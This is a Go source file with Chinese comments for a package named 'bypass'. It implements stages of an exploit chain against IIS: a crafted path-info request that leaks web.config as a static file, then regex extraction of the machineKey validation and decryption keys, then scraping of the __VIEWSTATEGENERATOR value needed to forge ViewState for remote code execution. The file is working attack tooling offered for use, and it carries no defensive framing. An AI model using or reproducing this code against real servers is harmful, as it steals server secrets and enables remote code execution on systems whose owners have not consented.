// Package bypass 实现 IIS NamesIIS 补丁绕过链：
// path-info 长度重写 + stale query → 源码泄露 → machineKey → ViewState RCE。
// 与 NemesIIS / CVE-2026-142748 的 VB .cctor 反射链完全不同，不得混用。
package bypass

import (
	"fmt"
	"regexp"
	"strings"
)

// LeakPath 是文章验证过的泄露请求目标。
// 关键长度：lengthDiff=8；PATH_TRANSLATED 37→29(web.config)；
// 物理后缀 \?\..=5；8-5=3=.js，最终 StaticFileHandler 把 web.config 当静态文件返回。
// 必须用原始 socket 发送，禁止任何库归一化 .. / \ / ?。
const LeakPath = `/(X(A))/web.config.js/ssssss/..?\..\\\?q=1`

// MachineKey 是从泄露的 web.config 中提取的键与算法。
type MachineKey struct {
	ValidationKey   string
	DecryptionKey   string
	ValidationAlg   string // 默认 HMACSHA256
	DecryptionAlg   string // 默认 AES
	Raw             string
}

var (
	reValidKey   = regexp.MustCompile(`(?i)validationKey\s*=\s*"([^"]+)"`)
	reDecryptKey = regexp.MustCompile(`(?i)decryptionKey\s*=\s*"([^"]+)"`)
	reValidation = regexp.MustCompile(`(?i)\bvalidation\s*=\s*"([^"]+)"`)
	reDecryption = regexp.MustCompile(`(?i)\bdecryption\s*=\s*"([^"]+)"`)
)

// ParseMachineKey 从 web.config XML 文本里提取 machineKey。
// validation/decryption 属性缺省时按 .NET 默认 HMACSHA256/AES 处理。
func ParseMachineKey(xmlText string) (MachineKey, error) {
	var mk MachineKey
	mk.Raw = xmlText

	if m := reValidKey.FindStringSubmatch(xmlText); m != nil {
		mk.ValidationKey = m[1]
	}
	if m := reDecryptKey.FindStringSubmatch(xmlText); m != nil {
		mk.DecryptionKey = m[1]
	}
	mk.ValidationAlg = "HMACSHA256"
	if m := reValidation.FindStringSubmatch(xmlText); m != nil {
		mk.ValidationAlg = m[1]
	}
	mk.DecryptionAlg = "AES"
	if m := reDecryption.FindStringSubmatch(xmlText); m != nil {
		mk.DecryptionAlg = m[1]
	}

	var missing []string
	if mk.ValidationKey == "" {
		missing = append(missing, "validationKey")
	}
	if mk.DecryptionKey == "" {
		missing = append(missing, "decryptionKey")
	}
	if len(missing) > 0 {
		return mk, fmt.Errorf("web.config 中未找到: %s（可能泄露失败或站点无显式 machineKey）",
			strings.Join(missing, ", "))
	}
	return mk, nil
}

// LooksLikeWebConfig 粗略判断响应体是否为 web.config（避免把 404 页面当成功）。
func LooksLikeWebConfig(body string) bool {
	l := strings.ToLower(body)
	return strings.Contains(l, "<configuration") && strings.Contains(l, "machinekey")
}

// ExtractGenerator 从匿名 WebForms 页 HTML 中提取 __VIEWSTATEGENERATOR 的值。
func ExtractGenerator(htmlText string) (string, error) {
	patterns := []string{
		`(?i)name="__VIEWSTATEGENERATOR"[^>]*value="([^"]+)"`,
		`(?i)value="([^"]+)"[^>]*name="__VIEWSTATEGENERATOR"`,
		`(?i)id="__VIEWSTATEGENERATOR"[^>]*value="([^"]+)"`,
	}
	for _, p := range patterns {
		if m := regexp.MustCompile(p).FindStringSubmatch(htmlText); m != nil {
			return m[1], nil
		}
	}
	return "", fmt.Errorf("页面中未找到 __VIEWSTATEGENERATOR（目标需有匿名 WebForms 页）")
}
